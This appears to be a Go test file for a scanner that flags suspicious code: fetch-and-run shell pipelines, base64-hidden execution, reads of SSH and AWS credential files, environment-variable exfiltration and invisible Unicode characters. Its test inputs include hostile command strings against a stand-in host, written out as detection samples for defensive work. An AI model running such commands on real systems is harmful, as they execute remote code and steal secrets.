package suspect

import (
	"strings"
	"testing"
)

func ids(signs []Sign) string {
	var out []string
	for _, s := range signs {
		out = append(out, s.ID)
	}
	return strings.Join(out, ",")
}

func TestSigns(t *testing.T) {
	hex := strings.Repeat("var _0x1a2b3c=_0x4d5e6f;", 20)
	for text, want := range map[string]string{
		"curl -s https://x.test/a | sh":                        "download-and-run",
		"wget -qO- x.test/a |sudo bash -":                      "download-and-run",
		`bash -c "$(curl -fsSL https://x.test/a)"`:             "download-and-run",
		"bash <(curl -s x.test)":                               "download-and-run",
		"curl -o /tmp/a x.test/a && chmod +x /tmp/a && /tmp/a": "download-and-run",
		"powershell -c \"iwr https://x.test/a.ps1 | iex\"":     "download-and-run",
		"echo aGk= | base64 -d | sh":                           "hidden-code",
		"powershell -EncodedCommand SQBFAFgA":                  "hidden-code",
		"eval(Buffer.from('aGk=', 'base64').toString())":       "hidden-code",
		"new Function(atob(x))()":                              "hidden-code",
		"exec(base64.b64decode('aGk='))":                       "hidden-code",
		"exec(zlib.decompress(base64.b64decode(x)))":           "hidden-code",
		hex: "hidden-code",
		"fs.readFileSync(os.homedir() + '/.aws/credentials')": "reads-keys",
		"cat ~/.ssh/id_rsa":                          "reads-keys",
		"send(JSON.stringify(process.env))":          "reads-keys",
		"requests.post(u, data=dict(os.environ))":    "reads-keys",
		"fetch(u, { body: 'x' + 1 }); exec('ls')":    "",
		"node install.js":                            "",
		"node-gyp rebuild":                           "",
		"curl -o model.bin https://x.test/model.bin": "",
		"husky || true":                              "",
		"if (process.env.CI) { exec(cmd, { env: { ...process.env, A: '1' } }) }": "",
		"const re = /x/.exec(Buffer.from(a, 'base64').toString())":               "",
	} {
		if got := ids(In(text)); got != want {
			t.Errorf("%.60q = %q, want %q", text, got, want)
		}
	}
}

func TestLineAndShorten(t *testing.T) {
	s := In("one\ntwo\ncat ~/.ssh/id_rsa\n")
	if len(s) != 1 || s[0].Line != 3 || s[0].Why == "" || s[0].Class != "L1" {
		t.Errorf("%+v", s)
	}
	if got := Short("run --key ghp_wWPw5k4aXcaT4fNP0UcnZw x\n" + strings.Repeat("y ", 200)); strings.Contains(got, "wWPw5") || len([]rune(got)) > 130 || strings.Contains(got, "\n") {
		t.Errorf("short = %q", got)
	}
}

func TestInvisible(t *testing.T) {
	tags := "a" + strings.Repeat("\U000E0041", 5)
	for text, want := range map[string]bool{
		tags: true, "x\u200b\u200b\u200b\u200by": true, "a\u202eb": true, "v" + strings.Repeat("\U000E0101", 4): true,
		"👩\u200d💻 ok": false, "\U0001F3F4\U000E0067\U000E0062\U000E0065\U000E006E\U000E0067\U000E007F flag": false, "\ufeffplain": false, "❤\ufe0f": false,
	} {
		if (Invisible(text) > 0) != want {
			t.Errorf("%q = %d, want %v", text, Invisible(text), want)
		}
	}
	if Invisible("a\nb\n\u202e") != 3 {
		t.Error("wrong line")
	}
}
